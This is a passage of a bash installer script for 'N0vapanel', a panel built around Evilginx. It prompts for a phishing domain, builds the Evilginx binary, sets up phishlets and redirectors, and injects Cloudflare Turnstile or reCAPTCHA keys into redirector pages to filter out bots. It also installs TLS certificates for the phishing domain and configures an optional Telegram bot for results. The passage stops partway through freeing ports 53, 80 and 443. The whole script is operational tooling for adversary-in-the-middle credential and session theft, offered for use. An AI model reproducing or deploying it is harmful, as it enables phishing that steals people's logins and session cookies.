#!/usr/bin/env bash
# ═══════════════════════════════════════════════════════════════════════════════
#  N0vapanel + Evilginx — Full Automated Install Script
#  Works on fresh Debian/Ubuntu VPS
#  Run as root: chmod +x install.sh && ./install.sh
#  If interrupted (Ctrl+C), re-run and choose to resume from last checkpoint.
# ═══════════════════════════════════════════════════════════════════════════════

set -euo pipefail

# ── Colours ───────────────────────────────────────────────────────────────────
GREEN='\033[0;32m'; YELLOW='\033[1;33m'; RED='\033[0;31m'
CYAN='\033[0;36m'; BLUE='\033[0;34m'; BOLD='\033[1m'; NC='\033[0m'

log_step()    { echo -e "\n${YELLOW}${BOLD}[STEP] $*${NC}"; }
log_success() { echo -e "${GREEN}✓  $*${NC}"; }
log_info()    { echo -e "${BLUE}ℹ  $*${NC}"; }
log_warn()    { echo -e "${YELLOW}⚠  $*${NC}"; }
log_error()   { echo -e "${RED}✗  ERROR: $*${NC}"; exit 1; }

# ── Paths ─────────────────────────────────────────────────────────────────────
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
PANEL_DIR="$SCRIPT_DIR/panel"
BINARY="$SCRIPT_DIR/evilginx"
PHISHLETS_DIR="$SCRIPT_DIR/phishlets"
REDIRECTORS_DIR="$SCRIPT_DIR/redirectors"
DB_PATH="$HOME/.evilginx/data.db"
STATE_FILE="/tmp/n0va_install_state.env"
BOTCONFIG="$PANEL_DIR/botconfig.json"

# ── Checkpoint tracking ───────────────────────────────────────────────────────
COMPLETED_STEPS=()
save_checkpoint() {
    printf '%s\n' "${COMPLETED_STEPS[@]}" > "$STATE_FILE.steps"
}
mark_done() { COMPLETED_STEPS+=("$1"); save_checkpoint; }
already_done() { printf '%s\n' "${COMPLETED_STEPS[@]}" | grep -qx "$1"; }

# ── Ctrl+C trap — save state so user can resume ───────────────────────────────
trap_ctrlc() {
    echo -e "\n\n${YELLOW}${BOLD}⚠  Installation interrupted by user.${NC}"
    echo -e "${CYAN}State saved. Re-run this script and choose RESUME to continue from where you left off.${NC}\n"
    # Save inputs we've collected so far
    {
        [[ -n "${VPS_IP:-}"            ]] && echo "VPS_IP=$VPS_IP"
        [[ -n "${PHISH_DOMAIN:-}"      ]] && echo "PHISH_DOMAIN=$PHISH_DOMAIN"
        [[ -n "${TURNSTILE_SITE:-}"    ]] && echo "TURNSTILE_SITE=$TURNSTILE_SITE"
        [[ -n "${TURNSTILE_SECRET:-}"  ]] && echo "TURNSTILE_SECRET=$TURNSTILE_SECRET"
        [[ -n "${GOOGLE_SITE:-}"       ]] && echo "GOOGLE_SITE=$GOOGLE_SITE"
        [[ -n "${GOOGLE_SECRET:-}"     ]] && echo "GOOGLE_SECRET=$GOOGLE_SECRET"
        [[ -n "${CAPTCHA_TYPE:-}"        ]] && echo "CAPTCHA_TYPE=$CAPTCHA_TYPE"
        [[ -n "${TURNSTILE_DIR:-}"       ]] && echo "TURNSTILE_DIR=$TURNSTILE_DIR"
        [[ -n "${TELEGRAM_BOT_TOKEN:-}"  ]] && echo "TELEGRAM_BOT_TOKEN=$TELEGRAM_BOT_TOKEN"
        [[ -n "${TELEGRAM_CHAT_ID:-}"    ]] && echo "TELEGRAM_CHAT_ID=$TELEGRAM_CHAT_ID"
        [[ -n "${AUTOCERT:-}"            ]] && echo "AUTOCERT=$AUTOCERT"
        # CF cert content not saved to state file (contains newlines/special chars)
        # User will be re-prompted on resume if needed
    } > "$STATE_FILE"
    exit 130
}
trap trap_ctrlc INT TERM

# ── Banner ────────────────────────────────────────────────────────────────────
clear
echo -e "${BOLD}${CYAN}"
cat << 'BANNER'
  _   _  _____                                  _
 | \ | ||  _  |_   __ ___ _ __   __ _ _ __   ___| |
 |  \| || | | \ \ / / _ \ '_ \ / _` | '_ \ / _ \ |
 | |\  || |/ / \ V /  __/ |_) | (_| | | | |  __/ |
 |_| \_||___/   \_/ \___| .__/ \__,_|_| |_|\___|_|
                         |_|
         + N0vapanel Automated Installer
BANNER
echo -e "${NC}"

[[ $EUID -ne 0 ]] && log_error "Run this script as root (sudo ./install.sh)"

# ── Resume prompt ─────────────────────────────────────────────────────────────
if [[ -f "$STATE_FILE" ]]; then
    echo -e "${CYAN}${BOLD}A previous interrupted install was found.${NC}"
    read -rp "$(echo -e "${YELLOW}Resume from checkpoint? [Y/n]: ${NC}")" RESUME_CHOICE
    if [[ "${RESUME_CHOICE:-Y}" =~ ^[Yy]$ ]]; then
        source "$STATE_FILE"
        [[ -f "$STATE_FILE.steps" ]] && mapfile -t COMPLETED_STEPS < "$STATE_FILE.steps"
        log_success "Resuming — ${#COMPLETED_STEPS[@]} step(s) already completed"
        RESUMING=true
    else
        rm -f "$STATE_FILE" "$STATE_FILE.steps"
        RESUMING=false
    fi
else
    RESUMING=false
fi

# ─────────────────────────────────────────────────────────────────────────────
# STEP 0 — Collect all inputs up front
# ─────────────────────────────────────────────────────────────────────────────
collect_inputs() {
    if already_done "inputs" && [[ -n "${VPS_IP:-}" ]]; then
        log_info "Inputs already collected — resuming with: $VPS_IP / $PHISH_DOMAIN"
        return
    fi

    echo -e "${CYAN}${BOLD}╔══════════════════════════════════════════════╗"
    echo -e "║       N0vapanel Setup — Configuration        ║"
    echo -e "╚══════════════════════════════════════════════╝${NC}\n"

    # ── VPS IP ───────────────────────────────────────────────────────────────
    DETECTED_IP=$(curl -s -4 --max-time 5 ifconfig.me 2>/dev/null \
                  || curl -s -4 --max-time 5 api.ipify.org 2>/dev/null \
                  || hostname -I | awk '{print $1}')
    echo -e "${CYAN}Detected public IP: ${BOLD}${DETECTED_IP}${NC}"
    read -rp "$(echo -e "${YELLOW}VPS IP [Enter to use ${DETECTED_IP}]: ${NC}")" INPUT_IP
    VPS_IP="${INPUT_IP:-$DETECTED_IP}"
    log_success "IP: $VPS_IP"

    # ── Domain ───────────────────────────────────────────────────────────────
    while true; do
        read -rp "$(echo -e "${YELLOW}Phishing domain (e.g. example.com): ${NC}")" PHISH_DOMAIN
        [[ -n "$PHISH_DOMAIN" && "$PHISH_DOMAIN" == *.* ]] && break
        log_warn "Enter a valid domain (must contain a dot)."
    done
    log_success "Domain: $PHISH_DOMAIN"

    # ── Captcha type ──────────────────────────────────────────────────────────
    echo -e "\n${CYAN}${BOLD}Captcha / Bot Protection${NC}"
    echo -e "  ${YELLOW}1)${NC} Cloudflare Turnstile  (recommended)"
    echo -e "  ${YELLOW}2)${NC} Google reCAPTCHA v2/v3"
    echo -e "  ${YELLOW}3)${NC} None / skip"
    read -rp "$(echo -e "${YELLOW}Choose [1]: ${NC}")" CAPTCHA_CHOICE
    CAPTCHA_CHOICE="${CAPTCHA_CHOICE:-1}"

    case "$CAPTCHA_CHOICE" in
        1)
            CAPTCHA_TYPE="turnstile"
            echo -e "\n${CYAN}Cloudflare Turnstile Keys${NC}"
            echo -e "  Get at: ${BLUE}https://dash.cloudflare.com → Turnstile${NC}"
            while true; do
                read -rp "$(echo -e "${YELLOW}  Site key (public, injected into HTML): ${NC}")" TURNSTILE_SITE
                [[ -n "$TURNSTILE_SITE" ]] && break
                log_warn "Site key cannot be empty."
            done
            while true; do
                read -rp "$(echo -e "${YELLOW}  Secret key (private, server-side verify): ${NC}")" TURNSTILE_SECRET
                [[ -n "$TURNSTILE_SECRET" ]] && break
                log_warn "Secret key cannot be empty."
            done
            GOOGLE_SITE=""; GOOGLE_SECRET=""
            log_success "Turnstile configured: site=${TURNSTILE_SITE:0:8}..."
            ;;
        2)
            CAPTCHA_TYPE="recaptcha"
            echo -e "\n${CYAN}Google reCAPTCHA Keys${NC}"
            echo -e "  Get at: ${BLUE}https://www.google.com/recaptcha/admin${NC}"
            while true; do
                read -rp "$(echo -e "${YELLOW}  Site key (public): ${NC}")" GOOGLE_SITE
                [[ -n "$GOOGLE_SITE" ]] && break
                log_warn "Site key cannot be empty."
            done
            while true; do
                read -rp "$(echo -e "${YELLOW}  Secret key (private): ${NC}")" GOOGLE_SECRET
                [[ -n "$GOOGLE_SECRET" ]] && break
                log_warn "Secret key cannot be empty."
            done
            TURNSTILE_SITE=""; TURNSTILE_SECRET=""
            log_success "Google reCAPTCHA configured: site=${GOOGLE_SITE:0:8}..."
            ;;
        *)
            CAPTCHA_TYPE="none"
            TURNSTILE_SITE=""; TURNSTILE_SECRET=""; GOOGLE_SITE=""; GOOGLE_SECRET=""
            log_info "Captcha skipped"
            ;;
    esac

    # ── Telegram bot token + chat ID (optional) ──────────────────────────────
    echo -e "\n${CYAN}${BOLD}Telegram Bot (optional — press Enter to skip)${NC}"
    echo -e "  1) Get a token from @BotFather on Telegram."
    echo -e "  2) Get your chat ID from @userinfobot or @RawDataBot."
    read -rp "$(echo -e "${YELLOW}  Bot token (leave blank to skip): ${NC}")" INPUT_TG_TOKEN
    TELEGRAM_BOT_TOKEN=""
    TELEGRAM_CHAT_ID=""
    if [[ -n "$INPUT_TG_TOKEN" ]]; then
        # Validate token format + live-check against Telegram API
        while true; do
            if [[ ! "$INPUT_TG_TOKEN" =~ ^[0-9]{8,10}:[A-Za-z0-9_-]{35,}$ ]]; then
                log_warn "Token format looks invalid (expected  123456789:ABCdef...) — skipping Telegram."
                log_warn "You can set it later in the panel Config tab."
                INPUT_TG_TOKEN=""
                break
            fi
            log_info "Validating token with Telegram API..."
            TG_CHECK=$(curl -s --max-time 8 "https://api.telegram.org/bot${INPUT_TG_TOKEN}/getMe" 2>/dev/null || true)
            if echo "$TG_CHECK" | grep -q '"ok":true'; then
                TELEGRAM_BOT_TOKEN="$INPUT_TG_TOKEN"
                log_success "Telegram token accepted: ${TELEGRAM_BOT_TOKEN:0:10}..."
                # Now prompt for chat ID
                while true; do
                    read -rp "$(echo -e "${YELLOW}  Chat ID (digits, may start with -): ${NC}")" INPUT_TG_CHAT
                    if [[ "$INPUT_TG_CHAT" =~ ^-?[0-9]+$ ]]; then
                        TELEGRAM_CHAT_ID="$INPUT_TG_CHAT"
                        log_success "Telegram chat ID accepted: $TELEGRAM_CHAT_ID"
                        break
                    else
                        log_warn "Chat ID must be numeric (e.g. 123456789 or -100123456789). Try again."
                    fi
                done
                break
            else
                TG_ERR=$(echo "$TG_CHECK" | grep -oP '"description":"\K[^"]+' 2>/dev/null || echo "unknown error")
                log_warn "Telegram rejected this token: $TG_ERR"
                log_warn "Double-check the token from @BotFather and try again, or leave blank to skip."
                read -rp "$(echo -e "${YELLOW}  Bot token (leave blank to skip): ${NC}")" INPUT_TG_TOKEN
                [[ -z "$INPUT_TG_TOKEN" ]] && { log_info "Telegram skipped"; break; }
            fi
        done
    else
        log_info "Telegram skipped"
    fi

    # ── Autocert ──────────────────────────────────────────────────────────────
    echo -e "\n${CYAN}${BOLD}SSL Autocert (evilginx CertMagic / Let's Encrypt)${NC}"
    echo -e "  ${YELLOW}1)${NC} ON  — evilginx fetches certs automatically (DNS points directly at this VPS)"
    echo -e "  ${YELLOW}2)${NC} OFF — using Cloudflare proxy, nginx, or managing certs manually"
    read -rp "$(echo -e "${YELLOW}Choose [1]: ${NC}")" AUTOCERT_CHOICE
    case "${AUTOCERT_CHOICE:-1}" in
        2) AUTOCERT="off"; log_info "Autocert: OFF" ;;
        *) AUTOCERT="on";  log_success "Autocert: ON" ;;
    esac

    # ── Cloudflare Origin Certificate (only when autocert is OFF) ───────────
    CF_CERT_CONTENT=""; CF_KEY_CONTENT=""
    if [[ "$AUTOCERT" == "off" ]]; then
        echo -e "\n${CYAN}${BOLD}Cloudflare Origin Certificate${NC}"
        echo -e "  Go to: ${BLUE}Cloudflare Dashboard → SSL/TLS → Origin Server → Create Certificate${NC}"
        echo -e "  Leave all defaults (RSA, 15 years) → click Create.\n"

        # ── Paste certificate ────────────────────────────────────────────────
        echo -e "${YELLOW}  Paste your Origin Certificate below${NC}"
        echo -e "${CYAN}  (starts with -----BEGIN CERTIFICATE-----)${NC}"
        echo -e "${YELLOW}  Type END on a new line and press Enter when done:${NC}"
        CF_CERT_CONTENT=""
        while IFS= read -r line; do
            [[ "$line" == "END" ]] && break
            CF_CERT_CONTENT="${CF_CERT_CONTENT}${line}
"
        done
        if echo "$CF_CERT_CONTENT" | grep -q "BEGIN CERTIFICATE"; then
            log_success "Certificate captured ✓"
        else
            log_warn "That does not look like a certificate (missing BEGIN CERTIFICATE)"
            log_warn "You can place it manually after install at:"
            log_warn "  $HOME/.evilginx/crt/sites/${PHISH_DOMAIN}/fullchain.pem"
        fi

        # ── Paste private key ────────────────────────────────────────────────
        echo -e "\n${YELLOW}  Paste your Private Key below${NC}"
        echo -e "${CYAN}  (starts with -----BEGIN RSA PRIVATE KEY----- or -----BEGIN PRIVATE KEY-----)${NC}"
        echo -e "${RED}  Do NOT paste the certificate again here — this must be the KEY block${NC}"
        echo -e "${YELLOW}  Type END on a new line and press Enter when done:${NC}"
        CF_KEY_CONTENT=""
        while IFS= read -r line; do
            [[ "$line" == "END" ]] && break
            CF_KEY_CONTENT="${CF_KEY_CONTENT}${line}
"
        done
        if echo "$CF_KEY_CONTENT" | grep -q "BEGIN.*KEY"; then
            log_success "Private key captured ✓"
        elif echo "$CF_KEY_CONTENT" | grep -q "BEGIN CERTIFICATE"; then
            log_warn "You pasted the certificate again instead of the private key!"
            log_warn "Private key block starts with -----BEGIN RSA PRIVATE KEY----- or -----BEGIN PRIVATE KEY-----"
            log_warn "Place the correct key manually at:"
            log_warn "  $HOME/.evilginx/crt/sites/${PHISH_DOMAIN}/privkey.pem"
            CF_KEY_CONTENT=""
        else
            log_warn "Key looks incomplete — place it manually at:"
            log_warn "  $HOME/.evilginx/crt/sites/${PHISH_DOMAIN}/privkey.pem"
        fi
    fi
    # ── Summary + confirm ─────────────────────────────────────────────────────
    echo -e "\n${GREEN}${BOLD}Configuration Summary:"
    echo -e "  IP:            $VPS_IP"
    echo -e "  Domain:        $PHISH_DOMAIN"
    echo -e "  Captcha:       $CAPTCHA_TYPE"
    [[ "$CAPTCHA_TYPE" == "turnstile" ]] && echo -e "  Turnstile:     ${TURNSTILE_SITE:0:12}..."
    [[ "$CAPTCHA_TYPE" == "recaptcha" ]] && echo -e "  reCAPTCHA:     ${GOOGLE_SITE:0:12}..."
    [[ -n "$TELEGRAM_BOT_TOKEN"       ]] && echo -e "  Telegram:      ${TELEGRAM_BOT_TOKEN:0:10}... (chat: $TELEGRAM_CHAT_ID)"
    echo -e "  SSL Autocert:  $AUTOCERT"
    if [[ "$AUTOCERT" == "off" ]]; then
        echo -e "  CF Cert:       $(echo "$CF_CERT_CONTENT" | grep -q "BEGIN" && echo "provided" || echo "not provided")"
    fi
    echo -e "${NC}"

    read -rp "$(echo -e "${YELLOW}Continue? [Y/n]: ${NC}")" CONFIRM
    [[ "${CONFIRM:-Y}" =~ ^[Nn]$ ]] && collect_inputs

    mark_done "inputs"
}

# ─────────────────────────────────────────────────────────────────────────────
setup_swap() {
    already_done "swap" && { log_info "Swap: already configured"; return; }
    log_step "Configuring Swap Memory"

    if swapon --show=SIZE --noheadings 2>/dev/null | grep -q '.'; then
        log_info "Swap already active: $(free -h | awk '/Swap/ {print $2}')"
        mark_done "swap"; return
    fi

    TOTAL_RAM_MB=$(awk '/MemTotal/ {printf "%d", $2/1024}' /proc/meminfo)
    FREE_DISK_MB=$(df / --output=avail -m | tail -1 | tr -d ' ')
    log_info "RAM: ${TOTAL_RAM_MB}MB | Free disk: ${FREE_DISK_MB}MB"

    if   [[ $TOTAL_RAM_MB -lt 2048 ]]; then SWAP_MB=2048
    elif [[ $TOTAL_RAM_MB -lt 4096 ]]; then SWAP_MB=1024
    else SWAP_MB=512; fi

    if [[ $FREE_DISK_MB -lt $((SWAP_MB + 1024)) ]]; then
        SWAP_MB=$((FREE_DISK_MB / 2))
        [[ $SWAP_MB -lt 256 ]] && { log_warn "Disk too tight for swap — skipping"; mark_done "swap"; return; }
        log_warn "Disk tight — reduced swap: ${SWAP_MB}MB"
    fi

    log_info "Allocating ${SWAP_MB}MB swap..."
    fallocate -l "${SWAP_MB}M" /swapfile 2>/dev/null \
        || dd if=/dev/zero of=/swapfile bs=1M count="$SWAP_MB" status=none
    chmod 600 /swapfile; mkswap /swapfile > /dev/null; swapon /swapfile
    grep -q '/swapfile' /etc/fstab || echo '/swapfile none swap sw 0 0' >> /etc/fstab
    sysctl -w vm.swappiness=10 > /dev/null
    sysctl -w vm.vfs_cache_pressure=50 > /dev/null
    grep -q 'vm.swappiness' /etc/sysctl.conf 2>/dev/null || {
        echo 'vm.swappiness=10' >> /etc/sysctl.conf
        echo 'vm.vfs_cache_pressure=50' >> /etc/sysctl.conf
    }
    log_success "Swap: $(free -h | awk '/Swap/ {print $2}') | RAM: $(free -h | awk '/Mem/ {print $2}')"
    mark_done "swap"
}

# ─────────────────────────────────────────────────────────────────────────────
install_packages() {
    already_done "packages" && { log_info "Packages: already installed"; return; }
    log_step "Installing System Packages"
    apt-get update -qq
    DEBIAN_FRONTEND=noninteractive apt-get install -y -qq \
        wget curl git make unzip dos2unix ufw findutils tmux \
        python3 python3-yaml build-essential 2>/dev/null
    log_success "Packages ready"
    mark_done "packages"
}

# ─────────────────────────────────────────────────────────────────────────────
install_go() {
    already_done "go" && { log_info "Go: already installed"; export PATH="$PATH:/usr/local/go/bin:$HOME/go/bin"; return; }
    log_step "Installing / Verifying Go"
    export PATH="$PATH:/usr/local/go/bin"
    GO_MIN="1.21"; need_go=true

    if command -v go &>/dev/null; then
        CURRENT=$(go version | awk '{print $3}' | sed 's/go//')
        if [[ "$(printf '%s\n' "$GO_MIN" "$CURRENT" | sort -V | head -1)" == "$GO_MIN" ]]; then
            log_success "Go already installed: $(go version)"
            need_go=false
        else
            log_warn "Go $CURRENT too old (need $GO_MIN+) — upgrading"
        fi
    fi

    if $need_go; then
        GO_VER=$(curl -fsSL --max-time 10 "https://go.dev/VERSION?m=text" | head -1)
        ARCH=$(dpkg --print-architecture)
        case "$ARCH" in
            amd64) GO_ARCH="amd64" ;; arm64) GO_ARCH="arm64" ;;
            *) log_error "Unsupported architecture: $ARCH" ;;
        esac
        TARBALL="${GO_VER}.linux-${GO_ARCH}.tar.gz"
        log_info "Downloading $TARBALL..."
        curl -fsSL "https://go.dev/dl/$TARBALL" -o "/tmp/$TARBALL"
        rm -rf /usr/local/go
        tar -C /usr/local -xzf "/tmp/$TARBALL"
        rm -f "/tmp/$TARBALL"
        grep -q 'GOROOT=/usr/local/go' ~/.profile 2>/dev/null || {
            printf '\nexport GOROOT=/usr/local/go\nexport GOPATH=$HOME/go\nexport PATH=$GOPATH/bin:$GOROOT/bin:$PATH\n' >> ~/.profile
        }
        export PATH="/usr/local/go/bin:$HOME/go/bin:$PATH"
        log_success "Go installed: $(go version)"
    fi
    mark_done "go"
}

# ─────────────────────────────────────────────────────────────────────────────
install_node() {
    already_done "node" && { log_info "Node.js: already installed"; return; }
    log_step "Installing / Verifying Node.js"
    NODE_MIN=20; need_node=true

    if command -v node &>/dev/null; then
        NODE_VER=$(node -e "process.stdout.write(process.versions.node.split('.')[0])")
        if [[ "$NODE_VER" -ge "$NODE_MIN" ]]; then
            log_success "Node.js already installed: $(node -v)"
            need_node=false
        else
            log_warn "Node.js v$NODE_VER too old (need v$NODE_MIN+) — upgrading"
        fi
    fi

    if $need_node; then
        log_info "Installing Node.js v$NODE_MIN via NodeSource..."
        curl -fsSL "https://deb.nodesource.com/setup_${NODE_MIN}.x" | bash - > /dev/null 2>&1
        apt-get install -y -qq nodejs
        log_success "Node.js installed: $(node -v)"
    fi
    mark_done "node"
}

# ─────────────────────────────────────────────────────────────────────────────
unpack_bundles() {
    already_done "unpack" && { log_info "Bundles: already unpacked"; return; }
    log_step "Unpacking Bundled Zips"

    # ── Backend (evilhoster) ─────────────────────────────────────────────────
    BACKEND_ZIP="$SCRIPT_DIR/evilhoster.zip"
    if [[ -f "$BACKEND_ZIP" ]]; then
        log_info "Extracting evilhoster.zip → $SCRIPT_DIR"
        TMP_EH="$(mktemp -d)"
        unzip -q "$BACKEND_ZIP" -d "$TMP_EH"
        EH_INNER=$(find "$TMP_EH" -mindepth 1 -maxdepth 1 -type d | head -1)
        if [[ -n "$EH_INNER" ]]; then
            cp -rn "$EH_INNER/." "$SCRIPT_DIR/" 2>/dev/null || true
            log_success "Backend source extracted"
        else
            log_warn "evilhoster.zip had unexpected structure — skipping"
        fi
        rm -rf "$TMP_EH"
    else
        log_warn "evilhoster.zip not found alongside install.sh — skipping backend unpack"
    fi

    # ── Frontend (Node panel) ────────────────────────────────────────────────
    PANEL_ZIP="$SCRIPT_DIR/panel.zip"
    if [[ -f "$PANEL_ZIP" ]]; then
        log_info "Extracting panel.zip → $PANEL_DIR"
        mkdir -p "$PANEL_DIR"
        TMP_PL="$(mktemp -d)"
        unzip -q "$PANEL_ZIP" -d "$TMP_PL"
        PL_INNER=$(find "$TMP_PL" -mindepth 1 -maxdepth 1 -type d | head -1)
        if [[ -n "$PL_INNER" ]]; then
            cp -rn "$PL_INNER/." "$PANEL_DIR/" 2>/dev/null || true
            log_success "Panel extracted → $PANEL_DIR"
        else
            log_warn "panel.zip had unexpected structure — skipping"
        fi
        rm -rf "$TMP_PL"
    else
        log_warn "panel.zip not found alongside install.sh — skipping panel unpack"
    fi

    mark_done "unpack"
}

build_evilginx() {
    already_done "build" && [[ -f "$BINARY" ]] && { log_info "Build: binary already exists"; return; }
    log_step "Building Evilginx Binary"
    cd "$SCRIPT_DIR"
    PREBUILT="$SCRIPT_DIR/build/evilginx"

    # Try to build from source first
    if [[ -f go.mod ]] && command -v go &>/dev/null; then
        if make build; then
            # Root Makefile outputs build/evilginx; move/copy into runtime path.
            if [[ -f "$PREBUILT" ]]; then
                cp "$PREBUILT" "$BINARY"
            fi
            if [[ -f "$BINARY" ]]; then
                chmod +x "$BINARY"
                log_success "Built from source: $BINARY"
                mark_done "build"; return
            fi
            log_warn "Build completed but no runtime binary found at $BINARY or $PREBUILT"
        else
            log_warn "make build failed -- falling back to prebuilt binary"
        fi
    fi

    # Fallback: use prebuilt binary from build/
    if [[ -f "$PREBUILT" ]]; then
        cp "$PREBUILT" "$BINARY"
        chmod +x "$BINARY"
        log_success "Using prebuilt binary: $BINARY"
        mark_done "build"; return
    fi

    log_error "No evilginx binary found. Install Go and run make build, or place a prebuilt binary at $BINARY"
}

# ─────────────────────────────────────────────────────────────────────────────
fix_line_endings() {
    log_step "Fixing Script Line Endings"
    dos2unix "$0" 2>/dev/null || true
    find "$SCRIPT_DIR" -name "*.sh" -exec dos2unix {} \; 2>/dev/null || true
    log_success "Done"
}

# ─────────────────────────────────────────────────────────────────────────────
prepare_dirs() {
    already_done "dirs" && { log_info "Dirs: already prepared"; return; }
    log_step "Preparing Directories & Database"
    mkdir -p "$PHISHLETS_DIR" "$REDIRECTORS_DIR" "$HOME/.evilginx"

    PCOUNT=$(find "$PHISHLETS_DIR" -name "*.yaml" 2>/dev/null | wc -l)
    log_success "Phishlets: $PHISHLETS_DIR ($PCOUNT .yaml files)"

    # Populate redirectors/ from build/redirectors/ if present (default "main" redirector)
    if [[ -d "$SCRIPT_DIR/build/redirectors" ]]; then
        cp -rn "$SCRIPT_DIR/build/redirectors/." "$REDIRECTORS_DIR/" 2>/dev/null || true
        log_success "Copied default redirectors from build/ -> $REDIRECTORS_DIR"
    fi

    if [[ ! -s "$DB_PATH" ]]; then
        rm -f "$DB_PATH"; touch "$DB_PATH"
        log_success "data.db created: $DB_PATH"
    else
        log_info "data.db already exists"
    fi

    mkdir -p "$PANEL_DIR/attached_assets"
    ln -sf "$DB_PATH" "$PANEL_DIR/attached_assets/data.db" 2>/dev/null || true
    log_success "DB symlink: panel/attached_assets/data.db → $DB_PATH"
    mark_done "dirs"
}

# ─────────────────────────────────────────────────────────────────────────────
write_captcha_config() {
    already_done "captcha_config" && { log_info "Captcha config: already written"; return; }
    [[ "$CAPTCHA_TYPE" == "none" ]] && { log_info "Captcha: none — skipping config write"; return; }

    log_step "Writing Captcha Keys to Panel Config"
    mkdir -p "$PANEL_DIR"

    python3 -c "
import json, os
try:
    with open('$BOTCONFIG') as f:
        d = json.load(f)
except:
    d = {}
d['CAPTCHA_TYPE'] = '$CAPTCHA_TYPE'
d['TURNSTILE_SITE_KEY'] = '$TURNSTILE_SITE'
d['TURNSTILE_SECRET_KEY'] = '$TURNSTILE_SECRET'
d['GOOGLE_RECAPTCHA_SITE_KEY'] = '$GOOGLE_SITE'
d['GOOGLE_RECAPTCHA_SECRET_KEY'] = '$GOOGLE_SECRET'
if '$TELEGRAM_BOT_TOKEN':
    d['TELEGRAM_BOT_TOKEN'] = '$TELEGRAM_BOT_TOKEN'
if '$TELEGRAM_CHAT_ID':
    d['TELEGRAM_CHAT_ID'] = '$TELEGRAM_CHAT_ID'
with open('$BOTCONFIG', 'w') as f:
    json.dump(d, f, indent=2)
"
    log_success "Captcha keys written to $BOTCONFIG"
    mark_done "captcha_config"
}

# ─────────────────────────────────────────────────────────────────────────────
inject_captcha_keys() {
    already_done "inject" && { log_info "Key injection: already done"; return; }
    log_step "Injecting Captcha Keys into Redirector HTML"
    TURNSTILE_DIR=""

    TURNSTILE_INDEX=$(find "$REDIRECTORS_DIR" "$HOME/.evilginx/redirectors" \
                        -name "index.html" 2>/dev/null \
                      | xargs grep -l "turnstile\|SITE_KEY\|data-sitekey\|recaptcha" 2>/dev/null \
                      | head -1 || true)

    if [[ -z "$TURNSTILE_INDEX" ]]; then
        log_warn "No captcha index.html found in $REDIRECTORS_DIR — add redirectors and re-run, or use the panel Config tab to inject later."
        mark_done "inject"; return
    fi

    TURNSTILE_DIR=$(dirname "$TURNSTILE_INDEX")
    log_info "Found: $TURNSTILE_INDEX"

    if [[ "$CAPTCHA_TYPE" == "turnstile" && -n "$TURNSTILE_SITE" ]]; then
        TURNSTILE_SITE_ESCAPED=$(printf '%s' "$TURNSTILE_SITE" | sed 's/[\/&]/\\&/g')
        sed -i "s/YOUR_SITE_KEY_HERE/$TURNSTILE_SITE_ESCAPED/g"                                        "$TURNSTILE_INDEX"
        sed -i "s/TURNSTILE_SITE_KEY/$TURNSTILE_SITE_ESCAPED/g"                                        "$TURNSTILE_INDEX"
        sed -i "s/data-sitekey=\"[^\"]*\"/data-sitekey=\"$TURNSTILE_SITE_ESCAPED\"/g"                  "$TURNSTILE_INDEX"
        sed -Ei "s/sitekey:[[:space:]]*['\"][^'\"]*['\"]/sitekey: \"$TURNSTILE_SITE_ESCAPED\"/g"      "$TURNSTILE_INDEX"
        sed -Ei "s/\{[[:space:]]*turnstile_sitekey[[:space:]]*\}/$TURNSTILE_SITE_ESCAPED/g"           "$TURNSTILE_INDEX"
        log_success "Turnstile site key injected"
    fi

    if [[ "$CAPTCHA_TYPE" == "recaptcha" && -n "$GOOGLE_SITE" ]]; then
        GOOGLE_SITE_ESCAPED=$(printf '%s' "$GOOGLE_SITE" | sed 's/[\/&]/\\&/g')
        sed -i "s/GOOGLE_RECAPTCHA_SITE_KEY/$GOOGLE_SITE_ESCAPED/g"                               "$TURNSTILE_INDEX"
        sed -i "s/YOUR_RECAPTCHA_SITE_KEY/$GOOGLE_SITE_ESCAPED/g"                                 "$TURNSTILE_INDEX"
        sed -i "s/data-sitekey=\"[^\"]*\"/data-sitekey=\"$GOOGLE_SITE_ESCAPED\"/g"                "$TURNSTILE_INDEX"
        sed -Ei "s/sitekey:[[:space:]]*['\"][^'\"]*['\"]/sitekey: \"$GOOGLE_SITE_ESCAPED\"/g"    "$TURNSTILE_INDEX"
        log_success "Google reCAPTCHA site key injected"
    fi

    mark_done "inject"
}

# ─────────────────────────────────────────────────────────────────────────────
setup_cf_cert() {
    already_done "cf_cert" && { log_info "CF Origin cert: already installed"; return; }
    [[ "$AUTOCERT" != "off" ]] && return
    [[ -z "${CF_CERT_CONTENT:-}" || -z "${CF_KEY_CONTENT:-}" ]] && {
        log_warn "CF cert/key not provided — skipping. Manually place files at:"
        log_warn "  $HOME/.evilginx/crt/sites/${PHISH_DOMAIN}/fullchain.pem"
        log_warn "  $HOME/.evilginx/crt/sites/${PHISH_DOMAIN}/privkey.pem"
        return
    }

    log_step "Installing Cloudflare Origin Certificate"

    CERT_DIR="$HOME/.evilginx/crt/sites/${PHISH_DOMAIN}"
    mkdir -p "$CERT_DIR"

    printf "%s\n" "$CF_CERT_CONTENT" > "$CERT_DIR/fullchain.pem"
    printf "%s\n" "$CF_KEY_CONTENT"  > "$CERT_DIR/privkey.pem"

    chmod 644 "$CERT_DIR/fullchain.pem"
    chmod 600 "$CERT_DIR/privkey.pem"

    if [[ -s "$CERT_DIR/fullchain.pem" && -s "$CERT_DIR/privkey.pem" ]]; then
        log_success "Origin cert  → $CERT_DIR/fullchain.pem"
        log_success "Private key  → $CERT_DIR/privkey.pem"
        log_info "Evilginx will load these automatically on startup"
        mark_done "cf_cert"
    else
        log_warn "One or both cert files are empty — paste them manually:"
        log_warn "  $CERT_DIR/fullchain.pem"
        log_warn "  $CERT_DIR/privkey.pem"
    fi
}

# ─────────────────────────────────────────────────────────────────────────────
kill_port() {
    local PORT="$1"
    local PIDS
    PIDS=$(lsof -ti :"$PORT" 2>/dev/null || true)
    if [[ -n "$PIDS" ]]; then
        log_info "Port $PORT in use by PID(s): $PIDS — killing..."
        echo "$PIDS" | xargs kill -9 2>/dev/null || true
        sleep 1
        if lsof -ti :"$PORT" &>/dev/null; then
            log_warn "Port $PORT still in use after kill — something may respawn it"
        else
            log_success "Port $PORT freed"
        fi
    fi
    if command -v fuser &>/dev/null; then
        fuser -k "${PORT}/tcp" "${PORT}/udp" > /dev/null 2>&1 || true
    fi
}

setup_nameserver() {
    already_done "nameserver" && return
    log_step "Freeing Required Ports (53, 80, 443)"

    # ── Port 53 — DNS ─────────────────────────────────────────────────────────
    if [[ -f /etc/systemd/resolved.conf ]]; then
